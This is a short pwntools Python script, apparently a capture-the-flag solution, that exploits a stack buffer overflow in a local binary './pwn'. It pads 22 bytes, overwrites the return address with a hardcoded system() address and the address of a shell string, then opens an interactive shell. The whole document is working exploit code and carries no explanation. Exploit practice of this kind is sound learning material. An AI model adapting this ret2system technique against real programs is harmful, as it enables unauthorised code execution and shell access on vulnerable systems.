from pwn import *
p = process('./pwn')
offset = 22
sh = 0x080487ba
system = 0x080483D0
payload = b'a' * offset + p32(system) +p32(0) + p32(sh)
p.sendline(payload)
p.interactive()
